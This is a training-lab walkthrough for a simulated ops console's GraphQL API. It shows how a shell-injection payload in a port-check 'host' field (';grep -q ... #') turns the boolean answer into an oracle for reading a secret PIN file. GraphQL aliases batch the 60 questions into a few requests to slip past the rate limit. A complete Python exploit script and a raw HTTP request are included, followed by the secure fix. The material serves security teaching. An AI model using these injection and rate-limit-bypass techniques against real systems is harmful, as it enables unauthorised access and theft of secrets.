# Walkthrough — Ops console GraphQL: many port checks in one request

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` · **Worker:**
`portcheck-gql-01` (Debian, `/bin/sh` = dash, OpenBSD netcat)

## 1. Get a key and find the fields

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
             --data-binary "$1" "$NX/graphql"; echo; }
   ```

2. Ask the schema for its fields (introspection is on for `/graphql`):

   ```bash
   gql '{"query":"{ __schema { queryType { fields { name description } } mutationType { fields { name description } } } }"}'
   ```

   Two fields belong together: `portOpen(host, port): Boolean` — *rate limited: 10 requests a minute per API
   key* — and the mutation `unlockMaintenance(pin)`, which wants a six-digit PIN that NexaOps never shows.

## 2. Use the field normally

3. ```bash
   gql '{"query":"{ https: portOpen(host: \"web-01.nexaops.internal\", port: 443) telnet: portOpen(host: \"web-01.nexaops.internal\", port: 23) }"}'
   ```

   `{"data":{"https":true,"telnet":false}}`. `https:` and `telnet:` are **aliases**: the same field twice in
   one request, each answer under its own name.

## 3. Find out what decides the answer

4. A port check from a Linux box is usually `nc -z host port`: success means open. If the host reaches a
   shell, the *last* command's exit status decides the answer. Comment out the port with `#`:

   ```bash
   gql '{"query":"{ yes: portOpen(host: \";true #\", port: 22) no: portOpen(host: \";false #\", port: 22) }"}'
   ```

   `{"data":{"yes":true,"no":false}}`: you choose the answer. That is a **boolean oracle** — one bit per
   question, with any shell command as the question.

5. Ask about the PIN file. `grep -q '^..7'` succeeds when the third character is `7`:

   ```bash
   gql '{"query":"{ q: portOpen(host: \";grep -q ^..7 conf/maintenance.pin #\", port: 22) }"}'
   ```

## 4. Execute the objective: 60 questions, few requests

6. Six positions × ten digits is 60 questions, but only 10 requests a minute are allowed. The limit counts
   requests, so put one alias per digit — or all 60 — into a single query. This script asks one position per
   request (6 requests) and unlocks the switch:

   ```python
   import json, os, urllib.request

   NX, KEY = os.environ.get("NX", "http://127.0.0.1:8480"), os.environ["NEXAOPS_API_KEY"]

   def gql(query):
       req = urllib.request.Request(f"{NX}/graphql", data=json.dumps({"query": query}).encode(),
                                   headers={"Authorization": f"Bearer {KEY}", "Content-Type": "application/json"})
       return json.load(urllib.request.urlopen(req))

   pin = ""
   for position in range(6):
       fields = " ".join(f'd{d}: portOpen(host: ";grep -q ^{"." * position}{d} conf/maintenance.pin #", port: 22)'
                         for d in range(10))
       answers = gql("{ " + fields + " }")["data"]
       pin += next(name[1] for name, value in answers.items() if value)
   print("PIN", pin)
   print(gql(f'mutation {{ unlockMaintenance(pin: "{pin}") {{ unlocked agent sessionUntil }} }}'))
   ```

   ```text
   PIN 042917
   {'data': {'unlockMaintenance': {'unlocked': True, 'agent': 'portcheck-gql-01', 'sessionUntil': '…'}}}
   ```

The first request as raw HTTP (one alias per digit for the first position):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"{ d0: portOpen(host: \";grep -q ^0 conf/maintenance.pin #\", port: 22) d1: portOpen(host: \";grep -q ^1 conf/maintenance.pin #\", port: 22) … d9: portOpen(host: \";grep -q ^9 conf/maintenance.pin #\", port: 22) }"}
```

Guessing instead does not work: five wrong PINs lock `unlockMaintenance` until the lab is reset, and the
eleventh port-check request in a minute is refused with *Rate limit exceeded*.

## How completion is detected

The PIN is written to `conf/maintenance.pin` at every reset and never appears in any response. The Academy
marks the lab solved when `portcheck-gql-01` accepts the correct PIN in a `maintenance.unlock` operation while
the worker uses its vulnerable implementation — knowing the PIN proves it was read through the oracle.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset writes a new PIN).
2. `portOpen(host: "web-01.nexaops.internal", port: 443)` is still `true`.
3. `portOpen(host: ";true #", port: 22)` now returns `null` with the error
   `"host must be a host name or IP address."` — there is nothing left to ask.

## Why the fix works

```python
host = require_host(str_param(params, "host"), HOST_MESSAGE)            # IP address or RFC 1123 host name
ctx.run(["nc", "-z", "-w", "1", "--", host, str(port)], timeout=10)      # execve(): no shell
```

The boolean now answers exactly one question: is that port open. The rate limit was never the defence — it
counted HTTP requests, while aliases (and batched operations) multiply the work inside one request.
